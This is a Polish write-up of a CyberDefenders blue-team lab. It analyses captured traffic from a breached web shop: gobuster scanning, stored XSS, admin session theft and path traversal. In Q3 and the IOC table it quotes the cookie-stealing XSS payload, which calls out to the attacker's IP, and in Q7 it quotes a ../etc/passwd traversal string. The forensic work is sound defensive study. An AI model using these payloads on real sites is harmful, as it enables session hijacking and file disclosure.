# RetailBreach (CyberDefenders): analiza PCAP w Wireshark

Analiza ruchu sieciowego sklepu ShopSphere po włamaniu: rozpoznanie gobusterem, stored XSS, kradzież sesji administratora i path traversal.

| | |
|---|---|
| **Platforma** | CyberDefenders (Blue Team CTF) |
| **Lab** | RetailBreach |
| **Kategoria** | Network Forensics, analiza ruchu HTTP |
| **Plik** | `RetailBreach.pcap` (14 696 pakietów) |
| **Narzędzia** | Wireshark, CyberChef, AbuseIPDB |
| **Czas zdarzeń** | 2024-03-29, ok. 12:00 do 12:12 UTC |

> Lab jest środowiskiem szkoleniowym. Adresy IP, tokeny sesji i payloady w tym raporcie pochodzą z pliku PCAP z labu, nie z realnego klienta.

---

## 1. Streszczenie

W ruchu zarejestrowanym przy serwerze sklepu ShopSphere (`73.124.17.52`) widać kompletny łańcuch ataku z jednego adresu: **`111.224.180.128`** (CHINANET, Hebei, Chiny).

1. Rozpoznanie katalogów narzędziem **gobuster 3.6** (seria żądań kończących się `404`).
2. **Stored XSS** w formularzu opinii `/reviews.php`. Payload kradnie ciasteczko sesyjne.
3. Administrator (`135.143.142.5`) otwiera `/reviews.php` o **12:09:50 UTC** i jego przeglądarka wykonuje skrypt.
4. Po 72 sekundach atakujący używa **tego samego `PHPSESSID`** z własnego adresu i innej przeglądarki (przejęcie sesji).
5. W panelu administratora atakujący otwiera `/admin/log_viewer.php` i próbuje odczytać `/etc/passwd` przez parametr `file` (**path traversal**).

---

## 2. Scenariusz

ShopSphere, duża platforma e-commerce, od kilku dni notuje nietypowe logowania administratorów w nocy oraz skargi klientów na nieoczekiwane zmiany na kontach. Zadanie: na podstawie przechwyconego ruchu ustalić, jak atakujący dostali się do systemu, jakich metod użyli i jaki jest zasięg incydentu.

---

## 3. Przygotowanie w Wireshark

- Format czasu: *View → Time Display Format → Date and Time of Day*. Kolumna `Time` pokazuje czas UTC. Potwierdzenie: nagłówek `Date: ... GMT` w odpowiedzi serwera zgadza się z czasem pakietu (np. POST o `12:08:47`, odpowiedź `Date: Fri, 29 Mar 2024 12:08:47 GMT`).
- Dodana kolumna **User-Agent**: prawy klik na polu `User-Agent` w sekcji HTTP, *Apply as Column*. Dzięki temu narzędzia i przeglądarki widać w liście pakietów bez otwierania każdego z nich.
- Filtry wpisywałem w pasku filtrów wyświetlania.

---

## 4. Analiza krok po kroku

### Q1: Adres IP atakującego

> *Identifying an attacker's IP address is crucial for mapping the attack's extent and planning an effective response. What is the attacker's IP address?*

**Odpowiedź:** `111.224.180.128`

**Filtr:**
```
http and http.response.code==200
```

**Co zrobiłem:** Zacząłem od odpowiedzi HTTP 200 serwera sklepu `73.124.17.52` i sprawdziłem, do kogo trafiają. Adres `111.224.180.128` pojawia się jako klient. W kolejnych krokach ten sam adres odpowiada za skanowanie gobusterem (Q2), wysłanie payloadu XSS (Q3) i próbę odczytu `/etc/passwd` (Q7), więc to jedno źródło całego ataku.

<img width="1920" height="771" alt="Zrzut ekranu (1779)" src="https://github.com/user-attachments/assets/c79cec97-7af9-4a03-8be8-025d26d91ac3" />


**Weryfikacja źródła w AbuseIPDB:** adres należy do CHINANET Hebei province network (AS4134, `chinatelecom.cn`), typ Fixed Line ISP, Shijiazhuang, Chiny. W bazie brak zgłoszeń (0%). Brak wpisu nie oznacza, że adres jest bezpieczny, bo adresy często zmieniają właściciela, a nie każdy atak jest zgłaszany.

Po stronie ofiary: serwer `73.124.17.52` (host `shopsphere.com`, Apache 2.4.52 na Ubuntu) leży w zakresie `73.0.0.0/8` przypisanym do Comcast (USA). Ruch to więc klient z Chin, który łączy się z serwerem w USA.

Taki kierunek ruchu wydał mi się podejrzany jako pierwszy sygnał (amerykański e-commerce i klient z chińskiego ISP, który generuje bardzo dużo żądań). Sama geolokalizacja nie jest jednak dowodem, bo klient sklepu może legalnie łączyć się z Chin lub przez VPN. Podejrzenie potwierdziły dopiero kolejne kroki: skan gobusterem, payload XSS i użycie skradzionej sesji.

<img width="1801" height="789" alt="Zrzut ekranu (1780)" src="https://github.com/user-attachments/assets/9cd61506-7a6d-49a9-918b-383cd6b04351" />


---

### Q2: Narzędzie do brute-force katalogów

> *The attacker used a directory brute-forcing tool to discover hidden paths. Which tool did the attacker use to perform the brute-forcing?*

**Odpowiedź:** `gobuster`

**Filtr i metoda:**
```
tcp.stream eq 43
```
Prawy klik na pakiecie → *Follow → HTTP Stream*.

**Co zobaczyłem:** w jednym połączeniu TCP (stream 43, 101 pakietów klienta) żądania lecą w odstępach milisekund: `GET /.cvs`, `/.profile`, `/.swf`, `/@`, `/_backup`, `/_code`, `/_db_backups`. Serwer odpowiada `404 Not Found`. W nagłówku każdego żądania jest `User-Agent: gobuster/3.6`. Typowy wzorzec skanowania słownikiem: bardzo dużo żądań o nieistniejące ścieżki, bez przeglądania treści odpowiedzi.

<img width="1281" height="774" alt="Zrzut ekranu (1781)" src="https://github.com/user-attachments/assets/8a9ee281-3018-4aa2-9796-dd3a2f9d093b" />


Po dodaniu kolumny User-Agent to samo widać w liście pakietów:

<img width="1920" height="770" alt="Zrzut ekranu (1782)" src="https://github.com/user-attachments/assets/b8377ae9-5633-44b1-ac14-4a453aaffed8" />


---

### Q3: Payload XSS

> *Cross-Site Scripting (XSS) allows attackers to inject malicious scripts into web pages viewed by users. Can you specify the XSS payload that the attacker used to compromise the integrity of the web application?*

**Odpowiedź:** `<script>fetch('http://111.224.180.128/' + document.cookie);</script>`

**Filtr:**
```
http and ip.addr == 111.224.180.128 and http.request.method == POST
```
Wynik: dwa pakiety `POST /reviews.php` (nr 10042 o 12:07:37 i nr 10058 o 12:08:47), typ `application/x-www-form-urlencoded`.

<img width="1920" height="245" alt="Zrzut ekranu (1783)" src="https://github.com/user-attachments/assets/35afe3e9-4e0d-4536-8439-1aa10ef6a247" />


**Co zrobiłem:** otworzyłem *Follow → HTTP Stream* dla pakietu 10058 (stream 96). W treści żądania jest pole `review=` z payloadem zakodowanym w URL:

```
review=%3Cscript%3Efetch%28%27http%3A%2F%2F111.224.180.128%2F%27+%2B+document.cookie%29%3B%3C%2Fscript%3E
```

W nagłówkach: `Origin` i `Referer` wskazują na `shopsphere.com/reviews.php`, a `User-Agent` to Firefox 115 na Linuksie. Ciasteczko `PHPSESSID=rprah510186vkkdnfhpe11ea4l` to **własna sesja atakującego**, nie token ofiary. Serwer odpowiedział `200 OK` i wyświetlił stronę ShopSphere Reviews.

<img width="1283" height="761" alt="Zrzut ekranu (1784)" src="https://github.com/user-attachments/assets/e2ed00e5-782d-458a-8fc0-40adeab82425" />


**Dekodowanie w CyberChef** (operacja *URL Decode*):

```
<script>fetch('http://111.224.180.128/' + document.cookie);</script>
```

Skrypt wysyła `document.cookie` przeglądarki każdego, kto otworzy stronę z opinią, na serwer atakującego. To klasyczny **stored XSS** w polu opinii. Fakt, że `PHPSESSID` dało się odczytać z JavaScriptu, oznacza, że ciasteczko nie miało flagi `HttpOnly` (wniosek z przebiegu ataku).

<img width="1540" height="866" alt="Zrzut ekranu (1785)" src="https://github.com/user-attachments/assets/f0c47247-e663-4c00-b0b1-9293ef80a6da" />


---

### Q4: Pierwsza wizyta administratora na stronie z payloadem

> *Pinpointing the exact moment an admin user encounters the injected malicious script is crucial for understanding the timeline of a security breach. Can you provide the UTC timestamp when the admin user first visited the page containing the injected malicious script?*

**Odpowiedź:** `2024-03-29 12:09` (dokładnie 12:09:50 UTC)

**Filtr:**
```
http and http.request.uri contains "reviews.php"
```
Wynik: 7 pakietów. Kolejność: wizyta z `135.143.142.5` (11:50:53, przed atakiem), kilka żądań atakującego, dwa POST-y (12:07:37 i 12:08:47) i **`GET /reviews.php` z `135.143.142.5` o 12:09:50 (pakiet 10106)**. To pierwsza wizyta innego użytkownika po zapisaniu payloadu.

<img width="1920" height="767" alt="Zrzut ekranu (1786)" src="https://github.com/user-attachments/assets/9a438ca4-67ef-4d30-ab74-d04c6b086197" />


**Stream 100 (pakiet 10106):** `User-Agent` to Chrome 121 na Windows 10, `Referer: http://shopsphere.com/products.php`, a w nagłówku `Cookie` jest `PHPSESSID=lqkctf24s9h9lg67teu8uevn3q`. To sesja administratora, inna niż sesja atakującego i inna przeglądarka.

<img width="1286" height="770" alt="Zrzut ekranu (1787)" src="https://github.com/user-attachments/assets/4130acdf-7e59-43aa-adfb-377f63533b41" />


---

### Q5: Skradziony token sesji

> *The theft of a session token through XSS is a serious security breach that allows unauthorized access. Can you provide the session token that the attacker acquired and used for this unauthorized access?*

**Odpowiedź:** `lqkctf24s9h9lg67teu8uevn3q`

**Filtr:**
```
http and http.request.uri contains ".php" and ip.addr == 111.224.180.128 and frame contains "lqkctf24s9h9lg67teu8uevn3q"
```
Wynik: 9 pakietów z adresu atakującego, wszystkie z tym samym `PHPSESSID`, od `12:11:02` (pakiet 10149) do `12:12:12` (pakiet 10217).

<img width="1920" height="769" alt="Zrzut ekranu (1789)" src="https://github.com/user-attachments/assets/26290bfc-2669-4ba0-a282-2063cadf0c35" />



**Dowód przejęcia sesji:** ten sam token widać w dwóch miejscach, ale w różnych warunkach:

| | Administrator | Atakujący |
|---|---|---|
| Adres IP | `135.143.142.5` | `111.224.180.128` |
| Przeglądarka | Chrome 121, Windows 10 | Firefox 115, Linux |
| Czas | 12:09:50 | od 12:11:02 (72 s później) |

Jedna sesja używana z dwóch adresów IP i dwóch różnych klientów w ciągu ponad minuty to typowy wskaźnik session hijackingu. W przechwyconym ruchu nie pokazywałem samego żądania wysyłającego ciasteczko na serwer atakującego, więc potwierdzeniem kradzieży jest użycie tokenu przez atakującego.

---

### Q6: Wykorzystany skrypt

> *Identifying which scripts have been exploited is crucial for mitigating vulnerabilities in a web application. What is the name of the script that was exploited by the attacker?*

**Odpowiedź:** `log_viewer.php`

**Filtr:**
```
http and http.request.uri contains ".php" and ip.addr == 111.224.180.128
```
Wynik: 29 pakietów. Pokazuje całą ścieżkę atakującego po aplikacji: `/login.php`, `/reviews.php`, `/products.php`, `/admin/dashboard.php`, `/admin/review_manager.php`, `/admin/log_viewer.php` i na końcu `/admin/log_viewer.php?file=...`.

<img width="1920" height="766" alt="Zrzut ekranu (1788)" src="https://github.com/user-attachments/assets/7ea08669-3546-4e2e-98d1-cd3bea5fb978" />


**Kolejność w panelu admina po przejęciu sesji (UTC):**

| Czas | Pakiet | Żądanie |
|---|---|---|
| 12:11:20 | 10170 | `GET /admin/dashboard.php` |
| 12:11:36 | 10186 | `GET /admin/review_manager.php` |
| 12:11:45 | 10196 | `GET /admin/log_viewer.php` |
| 12:11:51 | 10205 | `GET /admin/log_viewer.php?file=error.log` |
| 12:12:12 | 10217 | `GET /admin/log_viewer.php?file=../../../../../etc/passwd` |

Najpierw atakujący używa skryptu zgodnie z przeznaczeniem (`file=error.log`), a potem podmienia wartość parametru `file` na ścieżkę z `../`. Skrypt przyjmuje nazwę pliku od użytkownika bez walidacji: **path traversal (local file inclusion)**.

---

### Q7: Payload do odczytu pliku systemowego

> *Exploiting vulnerabilities to access sensitive system files is a common tactic used by attackers. Can you identify the specific payload the attacker used to access a sensitive system file?*

**Odpowiedź:** `../../../../../etc/passwd`

**Filtr:**
```
tcp.stream eq 111
```
Stream 111 to żądanie `GET /admin/log_viewer.php?file=../../../../../etc/passwd` z ciasteczkiem `PHPSESSID=lqkctf24s9h9lg67teu8uevn3q` (skradziona sesja admina). Serwer odpowiedział `200 OK`, strona *Log Viewer - ShopSphere*.

Pięć poziomów `../` wychodzi z katalogu logów do korzenia systemu plików, a dalej `etc/passwd` to lista kont użytkowników systemu. To działanie rozpoznawcze: atakujący sprawdza, jakie konta istnieją na serwerze.

<img width="1282" height="766" alt="Zrzut ekranu (1792)" src="https://github.com/user-attachments/assets/971a9c42-758c-4caa-bdc8-ac3d7de34d58" />


---

## 5. 5W

| | |
|---|---|
| **Kto** | Atakujący: `111.224.180.128` (AS4134 CHINANET Hebei, Chiny), Firefox 115 na Linuksie, narzędzie gobuster 3.6. Ofiary: administrator `135.143.142.5` (Chrome 121, Windows 10) oraz serwer `shopsphere.com` (`73.124.17.52`). |
| **Co** | Stored XSS, kradzież ciasteczka sesyjnego, przejęcie sesji administratora, path traversal w panelu admina. |
| **Kiedy** | 2024-03-29, od ok. 12:00 do 12:12 UTC. Moment wykonania XSS u admina: 12:09:50 UTC. |
| **Gdzie** | `/reviews.php` (wstrzyknięcie), `/admin/dashboard.php` i `/admin/log_viewer.php` (panel admina i odczyt pliku). |
| **Dlaczego** | Uzyskanie dostępu administracyjnego i informacji o systemie. Interpretacja: odczyt `/etc/passwd` to krok rozpoznawczy przed dalszą eskalacją, ale tego etapu w ruchu nie widać. |
| **Jak** | Rozpoznanie (gobuster), formularz opinii bez walidacji i kodowania wyjścia, ciasteczko sesji dostępne dla JavaScriptu, brak powiązania sesji z IP lub przeglądarką, parametr `file` bez walidacji. |

---

## 6. IOC

| Typ | Wartość | Opis |
|---|---|---|
| IP | `111.224.180.128` | Atakujący, serwer odbierający skradzione ciasteczka |
| IP (ofiara) | `135.143.142.5` | Administrator, z którego pochodziło skradzione ciasteczko (nie jest złośliwy) |
| IP (serwer) | `73.124.17.52` | Serwer ShopSphere |
| Domena | `shopsphere.com` | Aplikacja web |
| User-Agent | `gobuster/3.6` | Skanowanie katalogów |
| User-Agent | `Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0` | Ręczne żądania atakującego |
| Payload | `<script>fetch('http://111.224.180.128/' + document.cookie);</script>` | Stored XSS |
| Payload (zakodowany) | `%3Cscript%3Efetch%28%27http%3A%2F%2F111.224.180.128%2F%27+%2B+document.cookie%29%3B%3C%2Fscript%3E` | Postać w treści POST |
| URI | `POST /reviews.php` | Miejsce wstrzyknięcia |
| URI | `/admin/log_viewer.php?file=../../../../../etc/passwd` | Path traversal |
| Sesja (skradziona) | `lqkctf24s9h9lg67teu8uevn3q` | `PHPSESSID` administratora użyty przez atakującego |
| Sesja (atakujący) | `rprah510186vkkdnfhpe11ea4l` | Własna sesja atakującego przy wysyłaniu POST |
